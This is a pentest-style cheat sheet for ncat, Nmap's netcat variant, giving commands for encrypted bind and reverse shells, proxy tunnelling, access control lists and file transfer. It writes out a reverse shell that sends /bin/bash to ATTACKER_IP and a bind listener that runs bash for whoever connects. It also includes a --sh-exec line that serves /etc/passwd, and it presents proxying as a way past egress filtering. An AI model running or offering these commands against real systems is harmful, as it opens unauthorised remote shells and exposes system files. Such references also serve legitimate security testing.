# Introduction

+ ncat is the modern, feature-rich netcat shipped with the nmap project — SSL/TLS support, proxying (HTTP/SOCKS4), access control, and broker mode.
+ The "safe" default when you need encrypted or proxied shells/relays; present on almost any box that has Nmap installed.
+ Supports `-e` execute, `--sh-exec` shell command strings, plus allow/deny access-control lists.

# Commands

1. **Encrypted bind shell listener:**
```bash
$ ncat -l 4444 --ssl
```
+ Automatic self-signed server cert; connect with `ncat -v --ssl HOST 4444`.

2. **Encrypted reverse shell:**
```bash
$ ncat --ssl ATTACKER_IP 4444 -e /bin/bash
```

3. **Through an HTTP(S) or SOCKS proxy:**
```bash
$ ncat --proxy http://proxy:8080 --ssl TARGET 443
```
+ Tunnels the connection through a proxy; great against egress-filtered networks that only allow web.

4. **Execute a shell command per connection (bind server):**
```bash
$ ncat -l 9000 -e /bin/bash
```
+ Or a command string: `ncat -l 9000 --sh-exec "cat /etc/passwd"`.

5. **ACL-controlled listener (whitelist only allowed clients):**
```bash
$ ncat -l 4444 --ssl --allow 10.0.0.0/24
```

6. **Simple file transfer:**
```bash
$ ncat -l 5555 > file
$ ncat HOST 5555 < file
```

## Options

+ `--ssl` — use TLS/SSL; `--ssl-verify` to verify server certs, `--ssl-cert/--ssl-key` for custom certs.
+ `--proxy proto:host:port` — connect via an HTTP or SOCKS4 proxy; `--proxy-auth user:pass`.
+ `-e cmd` / `--sh-exec cmd` — execute a binary or a shell command string on connection.
+ `--allow`/`--deny` — connection ACL (host/network lists); `--broker` for multi-client relay; `-u` for UDP.

## Notes

+ Kali ships nmap, so ncat is present: `apt install ncat` otherwise; Arch: `pacman -S nmap` (ncat is bundled in the nmap package).
+ Prefer `--ssl-verify` + custom certs in long-lived pivots; self-signed mode is fine for lab use.
+ `--broker` mode relays data between multiple clients (chat-style hub); `-u` switches to UDP.
+ Check your distro's `nc` symlink — `nc` may be OpenBSD netcat, whose flags (-X proxy style) differ; invoke `ncat` explicitly.
